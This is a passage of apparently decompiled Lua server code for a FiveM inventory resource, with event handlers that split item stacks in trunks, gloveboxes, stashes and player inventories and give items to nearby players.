    L9_2 = L9_2.NOEMPTYSLOTAVILABLEYOUR
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  L6_2 = tostring
  L7_2 = L5_2
  L6_2 = L6_2(L7_2)
  L5_2 = L6_2
  L6_2 = tonumber
  L7_2 = A0_2.amount
  L6_2 = L6_2(L7_2)
  if not (L6_2 < 1) then
    L7_2 = tonumber
    L8_2 = L4_2.amount
    L7_2 = L7_2(L8_2)
    if not (L6_2 >= L7_2) then
      goto lbl_129
    end
  end
  L7_2 = TriggerClientEvent
  L8_2 = "codem-inventory:client:notification"
  L9_2 = L1_2
  L10_2 = Locales
  L11_2 = Config
  L11_2 = L11_2.Language
  L10_2 = L10_2[L11_2]
  L10_2 = L10_2.notification
  L10_2 = L10_2.INVALODAMOUNTSPLIT
  L7_2(L8_2, L9_2, L10_2)
  do return end
  ::lbl_129::
  L7_2 = {}
  L8_2 = L4_2.name
  L7_2.name = L8_2
  L8_2 = L4_2.label
  if not L8_2 then
    L8_2 = L4_2.name
  end
  L7_2.label = L8_2
  L8_2 = L4_2.weight
  if not L8_2 then
    L8_2 = 0
  end
  L7_2.weight = L8_2
  L8_2 = L4_2.type
  if not L8_2 then
    L8_2 = "item"
  end
  L7_2.type = L8_2
  L7_2.amount = L6_2
  L8_2 = L4_2.useable
  if not L8_2 then
    L8_2 = false
  end
  L7_2.useable = L8_2
  L8_2 = L4_2.shouldClose
  if not L8_2 then
    L8_2 = false
  end
  L7_2.shouldClose = L8_2
  L8_2 = L4_2.description
  if not L8_2 then
    L8_2 = ""
  end
  L7_2.description = L8_2
  L7_2.slot = L5_2
  L8_2 = L4_2.image
  if not L8_2 then
    L8_2 = L4_2.name
    L9_2 = ".png"
    L8_2 = L8_2 .. L9_2
  end
  L7_2.image = L8_2
  L8_2 = L4_2.unique
  if not L8_2 then
    L8_2 = false
  end
  L7_2.unique = L8_2
  L8_2 = L4_2.info
  if not L8_2 then
    L8_2 = nil
  end
  L7_2.info = L8_2
  L3_2[L5_2] = L7_2
  L8_2 = tostring
  L9_2 = A0_2.item
  L9_2 = L9_2.slot
  L8_2 = L8_2(L9_2)
  L8_2 = L3_2[L8_2]
  L9_2 = tonumber
  L10_2 = L4_2.amount
  L9_2 = L9_2(L10_2)
  L10_2 = tonumber
  L11_2 = L6_2
  L10_2 = L10_2(L11_2)
  L9_2 = L9_2 - L10_2
  L8_2.amount = L9_2
  L8_2 = UpdateVehicleInventory
  L9_2 = A0_2.plate
  L10_2 = L3_2
  L8_2(L9_2, L10_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:splitItemTrunkClient"
  L10_2 = -1
  L11_2 = A0_2.plate
  L12_2 = A0_2.item
  L12_2 = L12_2.slot
  L13_2 = tostring
  L14_2 = A0_2.item
  L14_2 = L14_2.slot
  L13_2 = L13_2(L14_2)
  L13_2 = L3_2[L13_2]
  L13_2 = L13_2.amount
  L14_2 = L5_2
  L15_2 = L7_2
  L8_2(L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2)
end

L1_1(L2_1, L3_1)
L1_1 = RegisterNetEvent
L2_1 = "codem-inventory:server:splitItemGloveBox"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2
  L1_2 = tonumber
  L2_2 = source
  L1_2 = L1_2(L2_2)
  L2_2 = cooldown
  L2_2 = L2_2[L1_2]
  if L2_2 then
    return
  else
    L2_2 = cooldown
    L2_2[L1_2] = true
    L2_2 = SetTimeout
    L3_2 = 400
    function L4_2()
      local L0_3, L1_3
      L0_3 = cooldown
      L1_3 = L1_2
      L0_3[L1_3] = nil
    end

    L2_2(L3_2, L4_2)
  end
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = GloveBoxInventory
  L4_2 = A0_2.plate
  L3_2 = L3_2[L4_2]
  if L3_2 then
    L3_2 = GloveBoxInventory
    L4_2 = A0_2.plate
    L3_2 = L3_2[L4_2]
    L3_2 = L3_2.glovebox
  end
  if not L3_2 then
    L4_2 = TriggerClientEvent
    L5_2 = "codem-inventory:client:notification"
    L6_2 = L1_2
    L7_2 = Locales
    L8_2 = Config
    L8_2 = L8_2.Language
    L7_2 = L7_2[L8_2]
    L7_2 = L7_2.notification
    L7_2 = L7_2.GLOVEBOXINVENTORYNOTFOUND
    L4_2(L5_2, L6_2, L7_2)
    return
  end
  L4_2 = tostring
  L5_2 = A0_2.item
  L5_2 = L5_2.slot
  L4_2 = L4_2(L5_2)
  L4_2 = L3_2[L4_2]
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.ITEMNOTFOUNDINGIVENSLOT
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = tonumber
  L6_2 = L4_2.amount
  L5_2 = L5_2(L6_2)
  if L5_2 <= 1 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.CANNOTSPLIT
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = FindFirstEmptySlot
  L6_2 = L3_2
  L7_2 = A0_2.maxslot
  L5_2 = L5_2(L6_2, L7_2)
  if not L5_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.NOEMPTYSLOTAVILABLEYOUR
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  L6_2 = tostring
  L7_2 = L5_2
  L6_2 = L6_2(L7_2)
  L5_2 = L6_2
  L6_2 = tonumber
  L7_2 = A0_2.amount
  L6_2 = L6_2(L7_2)
  if not (L6_2 < 1) then
    L7_2 = tonumber
    L8_2 = L4_2.amount
    L7_2 = L7_2(L8_2)
    if not (L6_2 >= L7_2) then
      goto lbl_129
    end
  end
  L7_2 = TriggerClientEvent
  L8_2 = "codem-inventory:client:notification"
  L9_2 = L1_2
  L10_2 = Locales
  L11_2 = Config
  L11_2 = L11_2.Language
  L10_2 = L10_2[L11_2]
  L10_2 = L10_2.notification
  L10_2 = L10_2.INVALODAMOUNTSPLIT
  L7_2(L8_2, L9_2, L10_2)
  do return end
  ::lbl_129::
  L7_2 = {}
  L8_2 = L4_2.name
  L7_2.name = L8_2
  L8_2 = L4_2.label
  if not L8_2 then
    L8_2 = L4_2.name
  end
  L7_2.label = L8_2
  L8_2 = L4_2.weight
  if not L8_2 then
    L8_2 = 0
  end
  L7_2.weight = L8_2
  L8_2 = L4_2.type
  if not L8_2 then
    L8_2 = "item"
  end
  L7_2.type = L8_2
  L7_2.amount = L6_2
  L8_2 = L4_2.useable
  if not L8_2 then
    L8_2 = false
  end
  L7_2.useable = L8_2
  L8_2 = L4_2.shouldClose
  if not L8_2 then
    L8_2 = false
  end
  L7_2.shouldClose = L8_2
  L8_2 = L4_2.description
  if not L8_2 then
    L8_2 = ""
  end
  L7_2.description = L8_2
  L7_2.slot = L5_2
  L8_2 = L4_2.image
  if not L8_2 then
    L8_2 = L4_2.name
    L9_2 = ".png"
    L8_2 = L8_2 .. L9_2
  end
  L7_2.image = L8_2
  L8_2 = L4_2.unique
  if not L8_2 then
    L8_2 = false
  end
  L7_2.unique = L8_2
  L8_2 = L4_2.info
  if not L8_2 then
    L8_2 = nil
  end
  L7_2.info = L8_2
  L3_2[L5_2] = L7_2
  L8_2 = tostring
  L9_2 = A0_2.item
  L9_2 = L9_2.slot
  L8_2 = L8_2(L9_2)
  L8_2 = L3_2[L8_2]
  L9_2 = tonumber
  L10_2 = L4_2.amount
  L9_2 = L9_2(L10_2)
  L10_2 = tonumber
  L11_2 = L6_2
  L10_2 = L10_2(L11_2)
  L9_2 = L9_2 - L10_2
  L8_2.amount = L9_2
  L8_2 = UpdateVehicleGlovebox
  L9_2 = A0_2.plate
  L10_2 = L3_2
  L8_2(L9_2, L10_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:splitItemGloveboxClient"
  L10_2 = -1
  L11_2 = A0_2.plate
  L12_2 = A0_2.item
  L12_2 = L12_2.slot
  L13_2 = tostring
  L14_2 = A0_2.item
  L14_2 = L14_2.slot
  L13_2 = L13_2(L14_2)
  L13_2 = L3_2[L13_2]
  L13_2 = L13_2.amount
  L14_2 = L5_2
  L15_2 = L7_2
  L8_2(L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2)
end

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:splitItemStash"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2
  L1_2 = tonumber
  L2_2 = source
  L1_2 = L1_2(L2_2)
  L2_2 = cooldown
  L2_2 = L2_2[L1_2]
  if L2_2 then
    return
  else
    L2_2 = cooldown
    L2_2[L1_2] = true
    L2_2 = SetTimeout
    L3_2 = 400
    function L4_2()
      local L0_3, L1_3
      L0_3 = cooldown
      L1_3 = L1_2
      L0_3[L1_3] = nil
    end

    L2_2(L3_2, L4_2)
  end
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = ServerStash
  L4_2 = A0_2.stashId
  L3_2 = L3_2[L4_2]
  L3_2 = L3_2.inventory
  if not L3_2 then
    L4_2 = TriggerClientEvent
    L5_2 = "codem-inventory:client:notification"
    L6_2 = L1_2
    L7_2 = Locales
    L8_2 = Config
    L8_2 = L8_2.Language
    L7_2 = L7_2[L8_2]
    L7_2 = L7_2.notification
    L7_2 = L7_2.BACKPACKINVNOTFOUND
    L4_2(L5_2, L6_2, L7_2)
    return
  end
  L4_2 = tostring
  L5_2 = A0_2.item
  L5_2 = L5_2.slot
  L4_2 = L4_2(L5_2)
  L4_2 = L3_2[L4_2]
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.ITEMNOTFOUNDINGIVENSLOT
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = L4_2.amount
  if L5_2 <= 1 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.CANNOTSPLIT
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = FindFirstEmptySlot
  L6_2 = L3_2
  L7_2 = A0_2.maxslot
  L5_2 = L5_2(L6_2, L7_2)
  if not L5_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.NOEMPTYSLOTAVILABLEYOUR
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  L6_2 = tostring
  L7_2 = L5_2
  L6_2 = L6_2(L7_2)
  L5_2 = L6_2
  L6_2 = tonumber
  L7_2 = A0_2.amount
  L6_2 = L6_2(L7_2)
  if not (L6_2 < 1) then
    L7_2 = L4_2.amount
    if not (L6_2 >= L7_2) then
      goto lbl_120
    end
  end
  L7_2 = TriggerClientEvent
  L8_2 = "codem-inventory:client:notification"
  L9_2 = L1_2
  L10_2 = Locales
  L11_2 = Config
  L11_2 = L11_2.Language
  L10_2 = L10_2[L11_2]
  L10_2 = L10_2.notification
  L10_2 = L10_2.INVALODAMOUNTSPLIT
  L7_2(L8_2, L9_2, L10_2)
  do return end
  ::lbl_120::
  L7_2 = {}
  L8_2 = L4_2.name
  L7_2.name = L8_2
  L8_2 = L4_2.label
  if not L8_2 then
    L8_2 = L4_2.name
  end
  L7_2.label = L8_2
  L8_2 = L4_2.weight
  if not L8_2 then
    L8_2 = 0
  end
  L7_2.weight = L8_2
  L8_2 = L4_2.type
  if not L8_2 then
    L8_2 = "item"
  end
  L7_2.type = L8_2
  L7_2.amount = L6_2
  L8_2 = L4_2.useable
  if not L8_2 then
    L8_2 = false
  end
  L7_2.useable = L8_2
  L8_2 = L4_2.shouldClose
  if not L8_2 then
    L8_2 = false
  end
  L7_2.shouldClose = L8_2
  L8_2 = L4_2.description
  if not L8_2 then
    L8_2 = ""
  end
  L7_2.description = L8_2
  L7_2.slot = L5_2
  L8_2 = L4_2.image
  if not L8_2 then
    L8_2 = L4_2.name
    L9_2 = ".png"
    L8_2 = L8_2 .. L9_2
  end
  L7_2.image = L8_2
  L8_2 = L4_2.unique
  if not L8_2 then
    L8_2 = false
  end
  L7_2.unique = L8_2
  L8_2 = L4_2.info
  if not L8_2 then
    L8_2 = nil
  end
  L7_2.info = L8_2
  L3_2[L5_2] = L7_2
  L8_2 = tostring
  L9_2 = A0_2.item
  L9_2 = L9_2.slot
  L8_2 = L8_2(L9_2)
  L8_2 = L3_2[L8_2]
  L9_2 = tonumber
  L10_2 = L4_2.amount
  L9_2 = L9_2(L10_2)
  L10_2 = tonumber
  L11_2 = L6_2
  L10_2 = L10_2(L11_2)
  L9_2 = L9_2 - L10_2
  L8_2.amount = L9_2
  L8_2 = UpdateStashDatabase
  L9_2 = A0_2.stashId
  L10_2 = L3_2
  L8_2(L9_2, L10_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:UpdateStashItems"
  L10_2 = L1_2
  L11_2 = A0_2.stashId
  L12_2 = L3_2
  L8_2(L9_2, L10_2, L11_2, L12_2)
end

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:splitItem"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2
  L1_2 = tonumber
  L2_2 = source
  L1_2 = L1_2(L2_2)
  L2_2 = cooldown
  L2_2 = L2_2[L1_2]
  if L2_2 then
    return
  else
    L2_2 = cooldown
    L2_2[L1_2] = true
    L2_2 = SetTimeout
    L3_2 = 400
    function L4_2()
      local L0_3, L1_3
      L0_3 = cooldown
      L1_3 = L1_2
      L0_3[L1_3] = nil
    end

    L2_2(L3_2, L4_2)
  end
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = PlayerServerInventory
  L3_2 = L3_2[L2_2]
  if L3_2 then
    L3_2 = PlayerServerInventory
    L3_2 = L3_2[L2_2]
    L3_2 = L3_2.inventory
  end
  if not L3_2 then
    L4_2 = TriggerClientEvent
    L5_2 = "codem-inventory:client:notification"
    L6_2 = L1_2
    L7_2 = Locales
    L8_2 = Config
    L8_2 = L8_2.Language
    L7_2 = L7_2[L8_2]
    L7_2 = L7_2.notification
    L7_2 = L7_2.PLAYERINVENTORYNOTFOUND
    L4_2(L5_2, L6_2, L7_2)
    L4_2 = debugprint
    L5_2 = "D\196\176KKAT ENVANTER BULUNAMADI 1589 SATIR"
    L4_2(L5_2)
    return
  end
  L4_2 = tostring
  L5_2 = A0_2.item
  L5_2 = L5_2.slot
  L4_2 = L4_2(L5_2)
  L4_2 = L3_2[L4_2]
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.ITEMNOTFOUNDINGIVENSLOT
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = tonumber
  L6_2 = L4_2.amount
  L5_2 = L5_2(L6_2)
  if L5_2 <= 1 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.CANNOTSPLIT
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = FindFirstEmptySlot
  L6_2 = L3_2
  L7_2 = Config
  L7_2 = L7_2.MaxSlots
  L5_2 = L5_2(L6_2, L7_2)
  if not L5_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.NOEMPTYSLOTAVILABLEYOUR
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  L6_2 = tostring
  L7_2 = L5_2
  L6_2 = L6_2(L7_2)
  L5_2 = L6_2
  L6_2 = tonumber
  L7_2 = A0_2.amount
  L6_2 = L6_2(L7_2)
  if not (L6_2 < 1) then
    L7_2 = tonumber
    L8_2 = L4_2.amount
    L7_2 = L7_2(L8_2)
    if not (L6_2 >= L7_2) then
      goto lbl_131
    end
  end
  L7_2 = TriggerClientEvent
  L8_2 = "codem-inventory:client:notification"
  L9_2 = L1_2
  L10_2 = Locales
  L11_2 = Config
  L11_2 = L11_2.Language
  L10_2 = L10_2[L11_2]
  L10_2 = L10_2.notification
  L10_2 = L10_2.INVALODAMOUNTSPLIT
  L7_2(L8_2, L9_2, L10_2)
  do return end
  ::lbl_131::
  L7_2 = {}
  L8_2 = L4_2.name
  L7_2.name = L8_2
  L8_2 = L4_2.label
  if not L8_2 then
    L8_2 = L4_2.name
  end
  L7_2.label = L8_2
  L8_2 = L4_2.weight
  if not L8_2 then
    L8_2 = 0
  end
  L7_2.weight = L8_2
  L8_2 = L4_2.type
  if not L8_2 then
    L8_2 = "item"
  end
  L7_2.type = L8_2
  L7_2.amount = L6_2
  L8_2 = L4_2.useable
  if not L8_2 then
    L8_2 = false
  end
  L7_2.useable = L8_2
  L8_2 = L4_2.shouldClose
  if not L8_2 then
    L8_2 = false
  end
  L7_2.shouldClose = L8_2
  L8_2 = L4_2.description
  if not L8_2 then
    L8_2 = ""
  end
  L7_2.description = L8_2
  L8_2 = tonumber
  L9_2 = L5_2
  L8_2 = L8_2(L9_2)
  L7_2.slot = L8_2
  L8_2 = L4_2.image
  if not L8_2 then
    L8_2 = L4_2.name
    L9_2 = ".png"
    L8_2 = L8_2 .. L9_2
  end
  L7_2.image = L8_2
  L8_2 = L4_2.unique
  if not L8_2 then
    L8_2 = false
  end
  L7_2.unique = L8_2
  L8_2 = L4_2.info
  if not L8_2 then
    L8_2 = nil
  end
  L7_2.info = L8_2
  L3_2[L5_2] = L7_2
  L8_2 = tostring
  L9_2 = A0_2.item
  L9_2 = L9_2.slot
  L8_2 = L8_2(L9_2)
  L8_2 = L3_2[L8_2]
  L9_2 = tonumber
  L10_2 = L4_2.amount
  L9_2 = L9_2(L10_2)
  L9_2 = L9_2 - L6_2
  L8_2.amount = L9_2
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:client:splitItem"
  L10_2 = L1_2
  L11_2 = L5_2
  L12_2 = L3_2[L5_2]
  L13_2 = A0_2.item
  L13_2 = L13_2.slot
  L14_2 = tostring
  L15_2 = A0_2.item
  L15_2 = L15_2.slot
  L14_2 = L14_2(L15_2)
  L14_2 = L3_2[L14_2]
  L8_2(L9_2, L10_2, L11_2, L12_2, L13_2, L14_2)
  L8_2 = SetInventory
  L9_2 = L1_2
  L8_2(L9_2)
end

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:giveItemToPlayerNearby"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2, L19_2, L20_2, L21_2, L22_2
  L1_2 = source
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = PlayerServerInventory
  L3_2 = L3_2[L2_2]
  if L3_2 then
    L3_2 = PlayerServerInventory
    L3_2 = L3_2[L2_2]
    L3_2 = L3_2.inventory
  end
  if not L3_2 then
    L4_2 = TriggerClientEvent
    L5_2 = "codem-inventory:client:notification"
    L6_2 = L1_2
    L7_2 = Locales
    L8_2 = Config
    L8_2 = L8_2.Language
    L7_2 = L7_2[L8_2]
    L7_2 = L7_2.notification
    L7_2 = L7_2.PLAYERINVENTORYNOTFOUND
    L4_2(L5_2, L6_2, L7_2)
    L4_2 = debugprint
    L5_2 = "D\196\176KKAT ENVANTER BULUNAMADI 1791 SATIR"
    L4_2(L5_2)
    return
  end
  L4_2 = tostring
  L5_2 = A0_2.item
  L5_2 = L5_2.slot
  L4_2 = L4_2(L5_2)
  L4_2 = L3_2[L4_2]
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.ITEMNOTFOUNDINGIVENSLOT
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = tonumber
  L6_2 = A0_2.player
  L5_2 = L5_2(L6_2)
  if not L5_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.PLAYERNOTFOUND
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  L6_2 = GetPlayer
  L7_2 = L5_2
  L6_2 = L6_2(L7_2)
  if not L6_2 then
    L7_2 = TriggerClientEvent
    L8_2 = "codem-inventory:client:notification"
    L9_2 = L1_2
    L10_2 = Locales
    L11_2 = Config
    L11_2 = L11_2.Language
    L10_2 = L10_2[L11_2]
    L10_2 = L10_2.notification
    L10_2 = L10_2.PLAYERNOTFOUND
    L7_2(L8_2, L9_2, L10_2)
    return
  end
  if L4_2 then
    L7_2 = L4_2.type
    if "bag" == L7_2 then
      L7_2 = CheckBagItem
      L8_2 = L5_2
      L7_2 = L7_2(L8_2)
      L8_2 = tonumber
      L9_2 = L7_2
      L8_2 = L8_2(L9_2)
      L9_2 = tonumber
      L10_2 = Config
      L10_2 = L10_2.MaxBackPackItem
      L9_2 = L9_2(L10_2)
      if L8_2 > L9_2 then
        L8_2 = TriggerClientEvent
        L9_2 = "codem-inventory:client:notification"
        L10_2 = L1_2
        L11_2 = Locales
        L12_2 = Config
        L12_2 = L12_2.Language
        L11_2 = L11_2[L12_2]
        L11_2 = L11_2.notification
        L11_2 = L11_2.MAXBAGPACKITEM
        L8_2(L9_2, L10_2, L11_2)
        return
      end
    end
  end
  L7_2 = GetEntityCoords
  L8_2 = GetPlayerPed
  L9_2 = L1_2
  L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2, L19_2, L20_2, L21_2, L22_2 = L8_2(L9_2)
  L7_2 = L7_2(L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2, L19_2, L20_2, L21_2, L22_2)
  L8_2 = GetEntityCoords
  L9_2 = GetPlayerPed
  L10_2 = L5_2
  L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2, L19_2, L20_2, L21_2, L22_2 = L9_2(L10_2)
  L8_2 = L8_2(L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2, L19_2, L20_2, L21_2, L22_2)
  L9_2 = L7_2 - L8_2
  L9_2 = #L9_2
  if L9_2 > 5.0 then
    L10_2 = TriggerClientEvent
    L11_2 = "codem-inventory:client:notification"
    L12_2 = L1_2
    L13_2 = Locales
    L14_2 = Config
    L14_2 = L14_2.Language
    L13_2 = L13_2[L14_2]
    L13_2 = L13_2.notification
    L13_2 = L13_2.NEARBYPLAYERNOTFOUND
    L10_2(L11_2, L12_2, L13_2)
    return
  end
  L10_2 = Identifier
  L10_2 = L10_2[L5_2]
  if not L10_2 then
    L11_2 = TriggerClientEvent
    L12_2 = "codem-inventory:client:notification"
    L13_2 = L1_2
    L14_2 = Locales
    L15_2 = Config
    L15_2 = L15_2.Language
    L14_2 = L14_2[L15_2]
    L14_2 = L14_2.notification
    L14_2 = L14_2.PLAYERNOTFOUND
    L11_2(L12_2, L13_2, L14_2)
    return
  end
  L11_2 = PlayerServerInventory
  L11_2 = L11_2[L10_2]
  L11_2 = L11_2.inventory
  L12_2 = CheckInventoryWeight
  L13_2 = L11_2
  L14_2 = L4_2.weight
  L15_2 = L4_2.amount
  L14_2 = L14_2 * L15_2
  L15_2 = Config
  L15_2 = L15_2.MaxWeight
  L12_2 = L12_2(L13_2, L14_2, L15_2)
  if not L12_2 then
    L12_2 = TriggerClientEvent
    L13_2 = "codem-inventory:client:notification"
    L14_2 = L1_2
    L15_2 = Locales
    L16_2 = Config
    L16_2 = L16_2.Language
    L15_2 = L15_2[L16_2]
    L15_2 = L15_2.notification
    L15_2 = L15_2.NOEMPTYSLOTAVILABLETARGET
    L12_2(L13_2, L14_2, L15_2)
    return
  end
  L12_2 = FindFirstEmptySlot
  L13_2 = L11_2
  L14_2 = Config
  L14_2 = L14_2.MaxSlots
  L12_2 = L12_2(L13_2, L14_2)
  if not L12_2 then
    L13_2 = TriggerClientEvent
    L14_2 = "codem-inventory:client:notification"
    L15_2 = L1_2
    L16_2 = Locales
    L17_2 = Config
    L17_2 = L17_2.Language
    L16_2 = L16_2[L17_2]
    L16_2 = L16_2.notification
    L16_2 = L16_2.NOEMPTYSLOTAVILABLETARGET
    L13_2(L14_2, L15_2, L16_2)
    return
  end
  L13_2 = tostring
  L14_2 = L12_2
  L13_2 = L13_2(L14_2)
  L12_2 = L13_2
  L11_2[L12_2] = L4_2
  L13_2 = L11_2[L12_2]
  L13_2.slot = L12_2
  L13_2 = tostring
  L14_2 = A0_2.item
  L14_2 = L14_2.slot
  L13_2 = L13_2(L14_2)
  L13_2 = L3_2[L13_2]
  L13_2 = L13_2.amount
  if not L13_2 then
    L13_2 = 1
  end
  L14_2 = tostring
  L15_2 = A0_2.item
  L15_2 = L15_2.slot
  L14_2 = L14_2(L15_2)
  L3_2[L14_2] = nil
  L14_2 = Config
  L14_2 = L14_2.CashItem
  if L14_2 then
    L14_2 = L4_2.name
    if "cash" == L14_2 then
      L14_2 = AddMoney
      L15_2 = L5_2
      L16_2 = "cash"
      L17_2 = L4_2.amount
      L14_2(L15_2, L16_2, L17_2)
      L14_2 = GetItemsTotalAmount
      L15_2 = L1_2
      L16_2 = "cash"
      L14_2 = L14_2(L15_2, L16_2)
      L15_2 = GetPlayer
      L16_2 = L1_2
      L15_2 = L15_2(L16_2)
      L16_2 = Config
      L16_2 = L16_2.Framework
      if "qb" ~= L16_2 then
        L16_2 = Config
        L16_2 = L16_2.Framework
        if "oldqb" ~= L16_2 then
          goto lbl_256
        end
      end
      L16_2 = L15_2.Functions
      L16_2 = L16_2.SetMoney
      L17_2 = "cash"
      L18_2 = L14_2
      L16_2(L17_2, L18_2)
      goto lbl_261
      ::lbl_256::
      L16_2 = L15_2.setMoney
      L17_2 = tonumber
      L18_2 = L14_2
      L17_2, L18_2, L19_2, L20_2, L21_2, L22_2 = L17_2(L18_2)
      L16_2(L17_2, L18_2, L19_2, L20_2, L21_2, L22_2)
    end
  end
  ::lbl_261::
  L14_2 = TriggerClientEvent
  L15_2 = "codem-inventory:client:removeitemtoclientInventory"
  L16_2 = L1_2
  L17_2 = A0_2.item
  L17_2 = L17_2.slot
  L18_2 = L13_2
  L14_2(L15_2, L16_2, L17_2, L18_2)
  L14_2 = TriggerClientEvent
